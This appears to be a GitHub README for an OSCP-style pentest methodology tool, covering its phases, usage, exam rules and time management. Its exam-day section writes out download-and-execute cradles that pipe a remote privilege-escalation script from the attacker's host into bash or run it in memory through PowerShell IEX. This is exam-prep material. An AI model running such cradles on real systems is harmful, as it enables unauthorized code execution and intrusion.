# 🐺 The Husky Hacker — Methodology

> *"I still don't know what I am doing."* — TheHuskyHacker

A complete pentest methodology built from the courseware, available as an **interactive bash menu** and a **markdown checklist**.


## Methodology Phases

```
 🔍 Phase 1 — Enumeration
 💥 Phase 2 — Exploitation
 ⬆️  Phase 3 — Privilege Escalation
 🔀 Phase 4 — Pivoting & Tunneling
 🏰 Phase 5 — Active Directory
 🔑 Phase 6 — Password Attacks
 📦 Phase 7 — File Transfers
 🎯 Phase 8 — Quick Reference (Exam Day)
```

---

## Usage

### Interactive Bash Menu

```bash
# Make executable
chmod +x methodology.sh

# Run it
./methodology.sh
```

Navigate phases with number keys. Each phase shows commands with descriptions, tips, and warnings. Works in any terminal that supports ANSI colors.

### Markdown Checklist

Open `methodology-checklist.md` in your preferred editor:

- **Obsidian** — Full checkbox support, tick items as you go
- **Notion** — Import as markdown, checkboxes auto-convert
- **VS Code** — Markdown preview with checkbox rendering
- **GitHub** — Renders checkboxes natively

> 🐺 **Pro tip**: Copy the checklist per target so you can track progress on each box independently.

---

## Exam Day Setup

### Serve to targets

```bash
# Host methodology + tools from your attack box
python3 -m http.server 80
```

### Pair with toolbox.sh

```bash
# Stage all your tools first
./toolbox.sh /opt/tools

# Then reference methodology during the exam
./methodology.sh
```

### Pair with husky-privesc

Every foothold → run husky-privesc for automated enumeration:

```bash
# Linux
curl http://$LHOST/husky-privesc.sh | bash

# Windows (in-memory)
IEX(New-Object Net.WebClient).DownloadString('http://$LHOST/husky-privesc.ps1')
```

---

## Exam Restrictions Reminder

| Allowed | NOT Allowed |
|---------|-------------|
| msfvenom (payload gen) | sqlmap |
| Nmap / RustScan | Metasploit modules (except 1 target) |
| Manual SQLi | Auto-exploitation tools |
| All listed tools | Commercial tools |

---

## Time Management

| Target Type | Suggested Time |
|-------------|---------------|
| Standalone box | ~4 hours |
| AD set (3 machines) | ~6 hours |
| Break / sleep | When you need it |

> *"Just chug another monster and enumerate."* — TheHuskyHacker

---

## Related Projects

- [husky-privesc](https://github.com/TheHuskyHacker/husky-privesc) — Cross-platform privilege escalation enumeration
- [oscpguide.com](https://oscpguide.com) — OSCP prep platform
- [toolbox.sh](./toolbox.sh) — Pre-exam tool staging script


---

## Author

**Aaron Gaddis** — [@TheHuskyHacker](https://github.com/TheHuskyHacker)

- Blog: [husky-hacker-read.com](https://husky-hacker-read.com)
- YouTube: [@TheHuskeyHacker](https://youtube.com/@TheHuskeyHacker)
- Portfolio: [thehuskyhacker.com](https://thehuskyhacker.com)

---

*The pack doesn't quit. 🐺*
